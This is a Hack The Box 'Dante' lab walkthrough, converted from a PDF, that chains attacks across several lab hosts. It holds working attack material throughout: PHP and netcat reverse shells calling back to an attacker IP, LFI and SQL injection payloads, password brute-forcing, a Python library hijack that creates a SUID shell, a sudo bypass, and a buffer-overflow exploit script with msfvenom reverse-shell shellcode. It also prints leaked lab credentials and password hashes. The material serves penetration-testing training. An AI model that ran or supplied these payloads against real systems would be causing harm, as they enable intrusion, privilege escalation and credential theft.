# Dante

> Imported from `/mnt/hgfs/CTF/HTB/DANTE.pdf`
> Category: `misc`

## Page 1

Let’s scan the 10.10.110.0/24 subnet. We can initiate a ping sweep to identify active hosts
before scanning them.


  nmap -sn -T4 10.10.110.0/24 -oN active-hosts




The Nmap -sn flag disables port scanning and discovers hosts based on ICMP requests. It found
two active hosts, of which 10.10.110.2 can be ignored as it's the lab controller.




I'm nuts and bolts about you
Let’s do a full port SYN scan, with service and version enumeration to discover the ports open on
these hosts.


  nmap -T4 -sC -sV -p- --min-rate=1000 10.10.110.100

## Page 2

Nmap output reveals that the host 10.10.110.100 has ports 21 (FTP), 22 (SSH) and 65000 (HTTP)
open. Anonymous FTP login is enabled. Let's login to the FTP service with the credentials
anonymous / anonymous .

## Page 3

There's a todo.txt in the Transfer/Incoming folder. Let's download the file using the get
command.




The contents of the file:




The file mentions an LFI vulnerability in a site and discloses that the user James has weak
password.

Nmap output also shows that there is a robots.txt file present on the Apache server. This file is
used to tell web crawlers (search engines) to not to scan specified server paths and files. The first
flag can be found in the robots.txt .

## Page 4

It's easier this way
The entry in the robots.txt shows that the server has the WordPress CMS installed. Browsing to
the /wordpress folder confirms this.




We can assess WordPress security in a more automated way using wpscan.


  wpscan --url http://10.10.110.100:65000/wordpress --enumerate vp




The vp flag scans for vulnerable plugins. wpscan identified that the server has directory listing
enabled and the WordPress version is 5.4.1 , which is not the latest version. Checking for known
vulnerabilities on wpvulndb shows the results below.

## Page 5

However, none of these allow us to access the server directly. Let's enumerate users with wpscan.


  wpscan --url http://10.10.110.100:65000/wordpress --enumerate u




This identified the users admin and james . Let's also browse to Meet The Team page.

## Page 6

Save the employee names to names.txt .


  james
  kevin
  kalthazar
  aj
  nathan


The page Languages and Frameworks contains some details about the programming languages
that the team uses. Let's create a wordlist from this page using CeWL.


  cewl http://10.10.110.100:65000/wordpress/index.php/languages-and-frameworks >
  words.txt


Next, we can attempt to bruteforce the WordPress login with wpscan, with the generated
username and password lists.


  wpscan --url http://10.10.110.100:65000/wordpress --usernames names.txt --
  passwords words.txt

## Page 7

This revealed that the WordPress credentials james / Toyota are valid. It's also worth checking if
the gained credentials can be used to log into other services, such as SSH. However, this isn't
successful.




Navigate to /wordpress/wp-admin/ and login with the credentials.




Inspection of the Users page shows that james user is a member of the Administrator role. In
order to customize themes, WordPress allows members of the Administrator role to edit files
using its built-in editor. This can be leveraged execute commands on the server by inserting php
code in one of the files. Navigate to "Appearance" > "Theme Editor" and select the Twenty
Nineteen theme.

## Page 8

Update the 404.php page contents with the following:


  <?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.2/1234 0>&1'"); ?>




Next, stand up a listener on port 1234 and access the page /wordpress/wp-
content/themes/twentynineteen/404.php in order to trigger the reverse shell.

## Page 9

A shell on DANTE-WEB-NIX01 is received as www-data . Let's check the /home folder.




There are two users present on the server. We can try switching to james using the WordPress
password, in case they have reused it with their system account.




This is successful. Let's upgrade to a PTY shell using Python3.


  python3 -c 'import pty;pty.spawn("/bin/bash")'


The flag can be found in the user's home folder.

## Page 10

Show me the way
Checking the contents of the file .bash_history reveals MySQL credentials for the user
balthazar .




Let's make a note of the credentials. Enumeration of files having the SUID bit set returns the find
binary, which is owned by root.


  find / -perm -4000 2>/dev/null




As per the gtfobins reference, this can be exploited to gain root access on the server using the
command:


  find . -exec /bin/bash -p \; -quit

## Page 11

The flag can be found in the root folder.

## Page 12

Seclusion is an illusion
Running ifconfig shows that we are on the 172.16.1.0/24 subnet. Let's identify the live hosts
on the subnet using a ping sweep.


  for i in {1..255} ;do (ping -c 1 172.16.1.$i | grep "bytes from"|cut -d ' ' -
  f4|tr -d ':' &);done




This reveals a total of eleven hosts excluding our current host NIX01 , which has an internal IP
address of 172.16.1.100 . Let's add our public key to /root/.ssh/authorized_keys , and
upgrade to an SSH shell.

In order to further enumerate hosts on the 172.16.1.0/24 network from our machine, we can
set up a local SOCKS proxy.


  ssh -i id_rsa -D 1080 root@10.10.110.100


Edit /etc/proxychains.conf file to proxy requests through SOCKS port 1080.


  socks5 127.0.0.1 1080


ProxyChains is a tool that is capable of redirecting TCP connections through TOR, SOCKS and
HTTP/HTTPS proxy servers, and also allows us to chain multiple proxy servers together. Let's begin
by scanning the host 172.16.1.10 . The Nmap SYN scan is not proxy aware and there is limited
support for the Nmap --proxies option. Instead, we can use a TCP Connect Scan ( -sT ), which
uses the OS to issue a higher-level connect system call that routes the traffic through the proxy.


  proxychains nmap 172.16.1.10 -sT -sV -Pn -T5

## Page 13

This reveals that the host has ports 22 (SSH), 80 (HTTP), and 139/445 (Samba) open. Opening a
browser using proxychains and browsing to port 80 reveals a site for the Dante Hosting
company.


  proxychains firefox




Let's a take a look at the available pages.

## Page 14

Looking at the URL, we can see that the application includes different pages using a page
parameter. This is a good sign for a potential local file inclusion (LFI) vulnerability. Let's test this by
attempting to access /etc/passwd .


  http://172.16.1.10/nav.php?page=../../../../../../etc/passwd




This is successful, and we see the users frank and margaret . Let's connect to Samba service
using the smbclient tool.


  proxychains smbclient -L \\172.16.1.10

## Page 15

The login with root username and empty password is successful, which means that SMB NULL
sessions are permitted. There's a SlackMigration share. Let's connect to it using smbclient.


  proxychains smbclient \\\\172.16.1.10\\SlackMigration




The file admintasks.txt is present on the share, which we download to view its contents.


  get admintasks.txt




This states that the WordPress CMS is installed on the web root. Let's try to access it.

## Page 16

It seems that the WordPress CMS is not directly accessible. It could be case that the WordPress
CMS is installed to the web root directory /var/www/html/ , with the Dante hosting application
being served from a subdirectory. Let's confirm that by accessing the file
/var/www/html/index.html using the LFI vulnerability.




We can see that the default apache page present on web root. Let's attempt to load the
WordPress page index.php .


  http://172.16.1.10/nav.php?page=/var/www/html/wordpress/index.php




The error message confirms that the WordPress is installed in the web root. In general, WordPress
stores the database configuration in the file wp-config.php .

PHP provides various wrappers, which can be used for easier access of files, protocols or streams.
A complete list of wrappers can be found here. The php:// wrapper is enabled by default and is
used to interact with IO streams. For example: php://stdin and php://stdout can be used to
access input and output streams for the process, while php://input and php://output are
used to access request data. A useful wrapper is php://filter , which can be chained with
multiple filters to achieve the desired output.

For example, the filter php://filter/read=/resource=/etc/passwd reads the resource
/etc/passwd and outputs the contents. The read filter can be used to process the input with
various string operations, such as base64 encoding, ROT13 encoding etc.

The following filters will convert the contents of /etc/passwd to base64 and ROT13 respectively.

## Page 17

php://filter/read=convert.base64-encode/resource=/etc/passwd
  php://filter/read=string.rot13/resource=/etc/passwd


Let's try base64 encoding and including wp-config.php using the filter.


  172.16.1.10/nav.php?page=php://filter/convert.base64-
  encode/resource=/var/www/html/wordpress/wp-config.php




The wrapper encodes the given resource to base64 format. Let's decode the content and save it to
a file.


  curl "172.16.1.10/nav.php?page=php://filter/convert.base64-
  encode/resource=/var/www/html/wordpress/wp-config.php" | base64 -d > wp-
  config.php


Inspection of the file reveals database credentials, as expected.


  <?php
  <SNIP>
  /** The name of the database for WordPress */
  define( 'DB_NAME', 'database_name_here' );


  /** MySQL database username */
  define( 'DB_USER', 'margaret' );


  /** MySQL database password */
  define( 'DB_PASSWORD', 'STARS5678FORTUNE401' );
  <SNIP>
  ?>


Let's try these credentials on the SSH service.


  proxychains ssh margaret@172.16.1.10

## Page 18

We've successfully logged in as the user margaret, but have restricted shell access. vim is present
in the allowed commands. gtfobins reveals that we can use this to escape the restricted shell and
obtain full shell access. Run the command vim and execute the commands below.


  :set shell=/bin/bash
  :shell




A full shell is obtained on DANTE-NIX02 as margaret . The flag can be found in the home
directory.

## Page 19

Snake it 'til you make it
Enumeration of the user's home folder reveals a Slack subdirectory inside .config .




Previous enumeration mentioned that the Slack integration task was pending. In general, Slack
stores files for each user in the hidden /home/<user>/.config/Slack directory. When a Slack
admin exports their workspace data, it stores most of this in JSON format. After enumerating this
directory, we find some exported data, including chat logs, channel and workspace data.




Enumeration of the secure channel chat logs reveals a conversation between Margaret and
Frank, which contains potential credentials for the user frank .

## Page 20

Let's switch to frank using the obtained password.




There's an apache_restart.py script present in the home folder.




Let's check its contents.

## Page 21

import call
  import urllib
  url = urllib.urlopen(localhost)
  page= url.getcode()
  if page ==200:
            print ("We're all good!")
  else:
            print("We're failing!")
            call(["systemctl start apache2"], shell=True)


The script checks the apache2 server service status by sending a GET request to localhost . If
the response code is not equal to 200 then it restarts the service. It's worth noting that there is
no while loop in the script to repeat the check at regular intervals, which hints that a cronjob
may have been configured. We can confirm this by downloading and running pspy.




pspy output reveals that root is running the script every minute. The script is not writable by
frank , although it imports the call and urllib modules. Python has a list of search paths for
its libraries. This can be viewed by running the following commands.


  >>> import sys
  >>> sys.path
  ['', '/usr/lib/python2.7', '/usr/lib/python2.7/plat-x86_64-linux-gnu',
  '/usr/lib/python2.7/lib-tk', '/usr/lib/python2.7/lib-old',
  '/usr/lib/python2.7/lib-dynload', '/usr/local/lib/python2.7/dist-packages',
  '/usr/lib/python2.7/dist-packages']


Python first checks for modules in the current working directory, before looking in the other
paths. We can attempt to hijack loading of the legitimate call or urllib modules, so that our
malicious module is loaded instead. Let's create a urllib.py file in the /home/frank folder with
the contents below.


  import os
  os.system("cp /bin/sh /tmp/sh;chmod u+s /tmp/sh")


After a minute, we can see that the file /tmp/sh is created.

## Page 22

A root shell can be obtained by running the below command.


  /tmp/sh -p




Bash preserves the effective user id (i.e. root) when -p option is supplied at invocation, which
gives us root access. The flag can be found in the /root folder. Let's then add our SSH public key
to authorized_keys and delete the suid binary.

## Page 23

Feeling fintastic
Let's scan the host 172.16.1.17 next.


  proxychains nmap 172.16.1.17 -sT -sV -Pn -T5




Nmap reveals that the host has ports 80 (HTTP,) 139,445 (Samba) and 10000 (HTTP) open. Let's
browse to port 10000 .




The Webmin application is running on port 10000. Attempting to login using default credentials
isn't successful. Let's connect to the Samba service using smbclient.


  proxychains smbclient -L \\172.16.1.17

## Page 24

There we see the not-default forensics share.


  proxychains smbclient \\\\172.16.1.17\\forensics




The share contains a file called monitor . Let's download it.




The file command reveals that this is a pcap , which is a packet capture probably taken with
tcpdump or Wireshark . Let's analyze the file in Wireshark.


  wireshark monitor

## Page 25

The protocol statistics can be viewed by clicking on "Statistics" > "Protocol Hierarchy".




There is UDP as well as TCP traffic present. Under TCP, we can see that HTML Form URL Encoded
packets are present. These packets are transmitted using HTTP protocol. Let's filter for HTTP
packets.




Right-click on the HTTP POST request packet and click "Follow" > "HTTP Stream".




The packet reveals a POST request made to login to the Webmin application. Let's login to
Webmin application using the admin / password6543 credentials.

## Page 26

This was unsuccessful. Further inspection of the capture file reveals another POST request that
contains the password Password6543 .




Using this password we gain access to the application.




The dashboard shows that the version of Webmin is 1.900 . It also reports that versions below
1.930 are vulnerable to a remote exploit.

## Page 27

Searching for the known exploits for this version yields the below results.




Download the exploit from the roughiz repo, and then issue the following commands to obtain a
reverse shell.


  nc -lvnp 1234
  proxychains python webmin_exploit.py --rhost 172.16.1.17 --lhost 10.10.14.2 --
  lport 1234 -u admin -p Password6543

## Page 28

A shell on DANTE-NIX03 is received. Let's upgrade the shell to a PTY using Python.


  python -c 'import pty;pty.spawn("/bin/bash")'


The flag can be found in the root directory.

## Page 29

Let's take this discussion elsewhere
Next up, let's scan 172.16.1.13 .


  proxychains nmap 172.16.1.13 -sT -sV -Pn -T5




Nmap identified that the host has ports 80 (HTTP) and 443 (HTTPS) open. Browsing to port 80
reveals a XAMPP dashboard.




The phpmyadmin page is not remotely accessible.




Let's enumerate other files and folders hosted on port 80 using Gobuster.

## Page 30

gobuster dir -p socks5://127.0.0.1:1080 --url http://172.16.1.13/ -w common.txt




This identified a /discuss directory. Let's browse to this.

## Page 31

The blog heading says it is a Technical Discussion Forum , and searching for known exploits on
this term leads us to a potential exploit.




  # Exploit Title: Online Discussion Forum Site 1.0 - Remote Code Execution
  # Google Dork: N/A
  # Date: 2020-05-24
  # Exploit Author: Selim Enes 'Enesdex' Karaduman
  # Vendor Homepage: https://www.sourcecodester.com/php/14233/online-discussion-
  forum-site.html
  # Software Link: https://www.sourcecodester.com/download-code?
  nid=14233&title=Online+Discussion+Forum+Site
  # Version: 1.0 (REQUIRED)
  # Tested on: Windows 10 / Wamp Server
  # CVE : N/A
  Go to http://localhost/Online%20Discussion%20Forum%20Site/register.php register
  page to sign up
  Then fill other fields and upload the shell.php with following PHP-shell-code


  <?php
  $command = shell_exec($_REQUEST['cmd']);
  echo $command;
  ?>


  After the registration process is completed go to the following page and
  execute the os command via uploaded shell
  http://localhost/Online%20Discussion%20Forum%20Site/ups/shell.php?cmd=$THECODE-
  YOU-WANT-TO-EXECUTE


  Any unauthenticated attacker is able to execute arbitrary os command


Let's register a new user as described in the exploit by clicking on Sign Up button.

## Page 32

The registration form has the option to upload an image. Save the below code to shell.php and
upload it using the form.


  <?php echo exec($_GET["cmd"]);?>


Click on Submit to complete registration and upload the webshell.




The web shell can be accessed at /discussion/ups/shell.php .




Let's upgrade to a proper shell. First, stand up a local web server hosting nc.exe .


  python3 -m http.server 80

## Page 33

Download it to the host by issuing the following command in the browser.


  http://172.16.1.13/discuss/ups/shell.php?cmd=powershell wget
  http://10.10.14.2/nc.exe -o nc.exe


Next, stand up a Netcat listener on port 1234 ( nc -lvnp 1234 ) and issue the below command in
the browser to send a reverse shell.


  http://172.16.1.13/discuss/ups/shell.php?cmd=nc.exe -e cmd.exe 10.10.14.2 1234




A shell on DANTE-WS01 is received as gerald . The flag can be found in the desktop.

## Page 34

Compare my numbers
Checking the installed software on the host shows the non-default program Druva inSync is
installed.




The licence.txt reveals that the version of the software is 6.6.3.




Researching this online reveals that the disclosed version is vulnerable to a local privilege
escalation vulnerability. Let's download the exploit to the host.


  powershell wget 10.10.14.2/druva.py -o druva.py


As shown in the exploit usage instructions, we'll add gerald user to administrators group.

## Page 35

This is successful and we can see that the user gerald is now part of administrators group.




However, due to UAC (User Account Control) we are unable to read the flag on the Administrator
desktop. Let's download nc.exe and then run the exploit to send us a reverse shell.


  powershell wget 10.10.14.2/nc.exe -o C:\xampp\htdocs\discuss\ups\nc.exe
  c:\python27\python.exe druva.py "windows\system32\cmd.exe /C
  C:\xampp\htdocs\discuss\ups\nc.exe 10.10.14.2 4444 -e cmd.exe"


This is successful, and a shell as nt authority\system is received on DANTE-WS01 .

## Page 36

We are now able to read the flag.

## Page 37

Again and again
Let's now scan the host 172.16.1.12 .


  proxychains nmap 172.16.1.12 -sT -sV -Pn -T5




Nmap has identified that ports 21 (FTP), 80 (HTTP), 443 (HTTPS) and 3306 (MySQL) are open.
Browsing to port 80 reveals a XAMPP dashboard.




This doesn't seem interesting. Let's use Gobuster to find files and folders on the server.


  gobuster dir -p socks5://127.0.0.1:1080 --url http://172.16.1.12 -w common.txt

## Page 38

This identified the directory /blog . Let's browse to it.




The title of the blog says Responsive Blog , which after searching online we find is prone to a
SQL injection vulnerability. PoC code that exploits this vulnerability has been publicly released.
Let's attempt to validate the vulnerability by visiting the following URL.


  http://172.16.1.12/blog/category.php?id=2%27

## Page 39

This results in a SQL error, confirming that the application is vulnerable to SQL injection. sqlmap
tool can be used to automate the process of exploiting SQL injections. Let's use it to enumerate
the available databases.


  proxychains sqlmap -u http://172.16.1.12/blog/category.php?id=2 --dbs --batch


The --dbs option will enumerate the databases, while the --batch switch will use the default
options, without prompting us for further input.




A number of databases are identified. Let's dump the data from the flag database.


  proxychains sqlmap -u http://172.16.1.12/blog/category.php?id=2 -D flag --dump


The -D option is used to specify the database, while --dump retrieves information from all tables.

## Page 40

The flag can be seen in the flag table.

## Page 41

Five doctors
Let's enumerate the tables inside the blog_admin_db database using --table sqlmap option.


  proxychains sqlmap -u http://172.16.1.12/blog/category.php?id=2 -D
  blog_admin_db --table




The table membership_users contains information about the blog user. Let's dump the table
data.


  proxychains sqlmap -u http://172.16.1.12/blog/category.php?id=2 -D
  blog_admin_db -T membership_users --dump

## Page 42

The table contains MD5 password hashes. Save them to hashes.txt .


  21232f297a57a5a743894a0e4a801fc3
  442179ad1de9c25593cabf625c0badb7
  d6501933a2e0ea1f497b87473051417f


The hashes can be cracked using John The Ripper.


  john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-MD5




The tool has cracked two of the hashes, and the admin password is found to be admin . Let's login
to the blog as the admin.

## Page 43

From the admin panel it is possible to create blogs. The blog creation feature allows for image
upload. It is worth checking if it will allow us to upload a PHP web shell.




The Responsive blog doesn't allow uploading of PHP files.




Attempting to upload a valid image also doesn't work due to the strict file system permissions.

## Page 44

Let's move on to the other password cracked by John The Ripper. The credentials ben /
Welcometomyblog are found to work for SSH.




A shell on DANTE-NIX04 is obtained as ben . The flag can be found in the home folder.

## Page 45

Minus + minus = plus?
Checking the sudo entries for the user reveals that they can execute /bin/bash as any other user
apart from root .




Examination of /home and /etc/passwd reveals that julian is a system user. Let's switch to
that account by issuing the below command.


  sudo -u julian /bin/bash


There doesn't seem to be anything useful in Julian's home folder. We can enumerate the server
with common privilege escalation scripts such as LinEnum or LinPEAS.




LinPEAS highlighted that the sudo version is 1.8.27 , which is known to be vulnerable to a
security bypass. The following command can be executed to obtain a root shell.


  sudo -u#-1 /bin/bash




This is successful, and the flag can be found in the root directory.

## Page 46

As root, it is now possible to view /etc/shadow , which contains the password hashes for all the
users. Let's save the password hash for julian to a file.


  julian:$6$JuLl03Pm$CtdAUUPYSsYPz60TyYKhnoS/ycE5CS0x8h5PSzpwLsHNjAGA2A1oCMYh1Z9C
  qi.Pt.pwzDKy0GygjD/b31GSB.:18439:0:99999:7:::
  sshd:*:18471:0:99999:7:::


Using John The Ripper this can be cracked.


  john hash --wordlist=rockyou.txt




The password is cracked successfully. Let's make a note of it and move on.

## Page 47

Congratulations to a perfect pear
Next, let's scan the 172.16.1.102 host.


  proxychains nmap 172.16.1.102 -sT -Pn -T5




Nmap output reveals that ports 80 (HTTP), 135 (msrpc), 139 (NetBIOS), 443 (HTTPS), 445 (SMB),
3389 (RDP), and 5357 (wsdapi) are open. Let's browse to port 80.




The footer of the web page shows Online Marriage Registration System , which has a known
RCE vulnerability, for which an exploit has been published. The exploit requires valid user
credentials. Let's register a new user.

## Page 48

Run the exploit by issuing the following command.


  chmod +x exploit.sh
  proxychains ./exploit.sh -u http://172.16.1.102/ -m 1231231231 -p test -c
  "whoami"




This is successful. Stand up a web server on port 80 and download the Windows Netcat binary to
the host by issuing the commands below.


  python3 -m http.server 80
  proxychains ./exploit.sh -u http://172.16.1.102/ -m 1231231231 -p test -c
  "powershell wget 10.10.14.2/nc.exe -o nc.exe"


Next, start a local Netcat listener on port 4444, and run the exploit again with the following
payload.

## Page 49

nc -lvnp 1234
  proxychains ./exploit.sh -u http://172.16.1.102/ -m 1231231231 -p test -c
  "nc.exe -e cmd.exe 10.10.14.2 1234"




A shell on DANTE-WS03 is received as blake . The flag can be found on the desktop.

## Page 50

MinatoTW strikes again
Enumerating the host, we see that there's a non standard folder C:\Apps containing the file
SERVER.EXE .




Checking for locally running services shows that there is a service running on port 4444.




Let's forward this port to our local machine using plink.


  plink.exe -R 4444:127.0.0.1:4444 -l root -P 22 -pw toor 10.10.14.2


Now we can access the service.

## Page 51

Let's check the active connections using below command.


  netstat -o




We can now compare the process id with running services.


  tasklist|findstr 22304




From the result it is clear that the SERVER.EXE is running on port 4444 and it requires a valid
username. Let's stand up a listener on port 3333.


  nc -lvnp 3333 > server.exe


Run the below command on the host to download SERVER.EXE to our local machine.

## Page 52

nc.exe 10.10.14.2 3333 < c:\Apps\SERVER.EXE


Running the strings command on SERVER.EXE shows hardcoded credentials.




The service reports that the credentials are valid and quits.




We can use Ghidra to reverse the binary. Ghidra is an open source tool developed by NSA that
helps in disassembling binaries built for different operating systems. A major advantage of Ghidra
is that it will decompile the object code back to source code which helps us greatly in
understanding the flow of the binary. Let's open the binary in Ghidra and analyze the behaviour.

We can search for strings like Password to find the respective function. Let's navigate to Window
> Defined Strings and filter by putting the string Password in it.

## Page 53

Clicking on the string shows its corresponding function name in the Listing window. We can see
that the function FUN_10476cb0 contains these strings. Let's browse to this function from Symbol
Tree window.




We confirm that the function FUN_10476cb0 contains the password validation logic.
thunk_FUN_10484890 looks like a strcpy_s call, where it is copying the user input 2048 (0x800)
bytes in size to a destination buffer of only 1024 bytes in size.


  thunk_FUN_10484890(local_404,0x801,param_1,0x800);


This is a clear buffer overflow. Let's run the binary on our machine and add a rule to forward the
port.

Note: The target system (as of the time of writing) is Windows 10 Pro 64-bit (10.0.18363, Build
18363). Windows evaluation VMs can be downloaded from the Microsoft Developer site here.


  netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=3333
  connectaddress=127.0.0.1 connectport=4444 protocol=tcp


The command forwards the connection from port 3333 on 0.0.0.0 to port 4444 on localhost,
allowing us to access the service. Let's validate the vulnerability by sending more than 1024 bytes
of data in the password field.

## Page 54

python -c 'print "A"*2000'




The binary crashes upon sending 2000 A's.

Let's open the binary in Immunity Debugger and click Debug > Run . We can use the mona plugin
to generate a cyclic pattern, which will help to identify the 4 unique bytes that overwrite EIP. Let's
download the script and copy mona.py to the folder C:\Program Files (x86)\Immunity
Inc\Immunity Debugger\PyCommands . We can now use the pattern_create command to create
the pattern.


  !mona pattern_create 1500




Paste the generated pattern in the password field and hit return.




Returning to Immunity, we see that EIP was overwritten by 33694232 in hex, which is 3iB2 in
ASCII.

## Page 55

This can be found on the stack as 2Bi3 because x86 architecture follows little-endian notation.




Let's now find the offset at which EIP is overwritten. The pattern_offset command in mona can
be used to calculate this.


  !mona pattern_offset 33694232




We see that the offset was found at position 1028 of the input pattern. This means that the EIP
gets overwritten after 1028 bytes of data. Let’s verify this by trying to overwrite it with our desired
characters. We can use pwntools to script the connection and the sending / receiving of data.
Pwntools is designed to make exploit writing as simple as possible and allows for rapid
prototyping. It can be installed using pip.


  apt-get update
  apt-get install python3 python3-pip python3-dev git libssl-dev libffi-dev
  build-essential
  python3 -m pip install --upgrade pip
  python3 -m pip install --upgrade pwntools


The script accepts the IP address and port of the server as command line arguments.


  from pwn import *
  import sys


  if len(sys.argv) < 3:
            print "Usage: {} ip port".format(sys.argv[0])

## Page 56

sys.exit()


  ip = sys.argv[1]
  port = sys.argv[2]


  payload = "A" * 1028 + "B" * 4 + "C" * 500


  r = remote(ip, port)
  r.recvuntil(':')
  r.sendline("Admin")
  r.recvuntil(':')
  r.sendline(payload)


Let's create a payload of 1028 As followed by 4 Bs. If our calculation is correct, EIP should be
overwritten with the 4 Bs. Restart the server and execute the script.




Looking at the Registers section in Immunity, we see that EIP was overwritten by Bs, which verifies
our offset calculation.




Now that we have an EIP overwrite, we can use it to jump to an area that we control. Looking at
the stack on the bottom-right window, we see the start of our As as we scroll up.

## Page 57

We can jump to the top of the stack, which is pointed to by ESP. This can be achieved by using a
JMP ESP instruction, which jumps to the address pointed to by ESP. JMP ESP instructions can be
found using mona.


  !mona jmp -r esp


The -r flag specifies the register to jump to. Looking at the Log window we see that mona found
three JMP ESP instructions.




Let’s make EIP point to the first instruction and take control of program execution. Edit the script
and add the address of the JMP ESP instruction.


  # 0x10476d73 : jmp esp | ascii {PAGE_EXECUTE_READ} [server.exe] ASLR: False,
  Rebase: False, SafeSEH: True, OS: False, v-1.0- (E:\HackTheBox\bof\server.exe)
  payload = "A" * 1028 + "\x73\x6d\x47\x10" + "C" * 500


Due to little-endian notation, 0x10476d73 is represented as 0x73, 0x6d, 0x47, 0x10. Double-click
on this address in the Log window, right-click > Breakpoint > Toggle, or just hit F2 to set a
breakpoint.




Restart the server and run the script again. Once the breakpoint is hit, we see that EIP is
populated with the address of the JMP ESP instruction.




Hit F7 to single-step through the code. We can see that ESP is pointing to start of the Cs.

## Page 58

This is where we’ll place our shellcode to be executed by the program. The tool msfvenom is
useful for generating payloads in various formats. We can use it to generate 32-bit reverse shell
shellcode.


  msfvenom -p windows/shell_reverse_tcp LHOST=<your_local_ip> LPORT=9999 -f
  python




After generation, paste the shellcode into the script and edit it as follows:


  from pwn import *
  import sys


  if len(sys.argv) < 3:
              print "Usage: {} ip port".format(sys.argv[0])
              sys.exit()


  ip = sys.argv[1]
  port = sys.argv[2]


  buf =      b""
  buf += b"\xfc\xe8\x82\x00\x00\x00\x60\x89\xe5\x31\xc0\x64\x8b"
  buf += b"\x50\x30\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\x0f\xb7"
  buf += b"\x4a\x26\x31\xff\xac\x3c\x61\x7c\x02\x2c\x20\xc1\xcf"
  buf += b"\x0d\x01\xc7\xe2\xf2\x52\x57\x8b\x52\x10\x8b\x4a\x3c"
  buf += b"\x8b\x4c\x11\x78\xe3\x48\x01\xd1\x51\x8b\x59\x20\x01"
  buf += b"\xd3\x8b\x49\x18\xe3\x3a\x49\x8b\x34\x8b\x01\xd6\x31"
  buf += b"\xff\xac\xc1\xcf\x0d\x01\xc7\x38\xe0\x75\xf6\x03\x7d"
  buf += b"\xf8\x3b\x7d\x24\x75\xe4\x58\x8b\x58\x24\x01\xd3\x66"
  buf += b"\x8b\x0c\x4b\x8b\x58\x1c\x01\xd3\x8b\x04\x8b\x01\xd0"

## Page 59

buf += b"\x89\x44\x24\x24\x5b\x5b\x61\x59\x5a\x51\xff\xe0\x5f"
  buf += b"\x5f\x5a\x8b\x12\xeb\x8d\x5d\x68\x33\x32\x00\x00\x68"
  buf += b"\x77\x73\x32\x5f\x54\x68\x4c\x77\x26\x07\xff\xd5\xb8"
  buf += b"\x90\x01\x00\x00\x29\xc4\x54\x50\x68\x29\x80\x6b\x00"
  buf += b"\xff\xd5\x50\x50\x50\x50\x40\x50\x40\x50\x68\xea\x0f"
  buf += b"\xdf\xe0\xff\xd5\x97\x6a\x05\x68\xc0\xa8\xe1\x38\x68"
  buf += b"\x02\x00\x27\x0f\x89\xe6\x6a\x10\x56\x57\x68\x99\xa5"
  buf += b"\x74\x61\xff\xd5\x85\xc0\x74\x0c\xff\x4e\x08\x75\xec"
  buf += b"\x68\xf0\xb5\xa2\x56\xff\xd5\x68\x63\x6d\x64\x00\x89"
  buf += b"\xe3\x57\x57\x57\x31\xf6\x6a\x12\x59\x56\xe2\xfd\x66"
  buf += b"\xc7\x44\x24\x3c\x01\x01\x8d\x44\x24\x10\xc6\x00\x44"
  buf += b"\x54\x50\x56\x56\x56\x46\x56\x4e\x56\x56\x53\x56\x68"
  buf += b"\x79\xcc\x3f\x86\xff\xd5\x89\xe0\x4e\x56\x46\xff\x30"
  buf += b"\x68\x08\x87\x1d\x60\xff\xd5\xbb\xf0\xb5\xa2\x56\x68"
  buf += b"\xa6\x95\xbd\x9d\xff\xd5\x3c\x06\x7c\x0a\x80\xfb\xe0"
  buf += b"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x53\xff\xd5"


  payload = "A" * 1028 + "\x73\x6d\x47\x10" + "\x90" * 20 + buf + "C" * (500 -
  len(buf))


  r = remote(ip, port)
  r.recvuntil(':')
  r.sendline("Admin")
  r.recvuntil(':')
  r.sendline(payload)
  print r.recv(1024)


Let's stand up a listener on port 9999 and run the script.




This failed and Immunity Debugger shows an exception. This is due to presence of bad characters
in the shellcode. A bad character is simply a list of unwanted characters that can interrupt
shellcode execution.

There is no universal set of bad characters. Depending on the application and the developer logic,
there are different sets of bad characters for every program that we could encounter. Therefore,
we have to identify the bad characters in an application before writing the shell code. We can use
mona to create byte array that is used for the comparison. The byte array contains bytes ranging
from 00 to FF. This sequence helps us in identifying the bad characters.

## Page 60

mona stores the bytearray in bytearray.txt . Edit the script as follows.


  from pwn import *
  import sys


  if len(sys.argv) < 3:
            print "Usage: {} ip port".format(sys.argv[0])
            sys.exit()


  ip = sys.argv[1]
  port = sys.argv[2]


  badchars=
  ("\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\
  x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f"
  "\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x
  33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f"
  "\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x
  53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f"
  "\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x
  73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f"
  "\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x
  93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f"
  "\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\x
  b3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf"
  "\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\x
  d3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf"
  "\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\x
  f3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff")


  payload = "A" * 1028 + "\x73\x6d\x47\x10" + "\x90"*10 + badchars


  r = remote(ip, port)
  r.recvuntil(':')
  r.sendline("Admin")
  r.recvuntil(':')
  r.sendline(payload)
  print r.recv(1024)


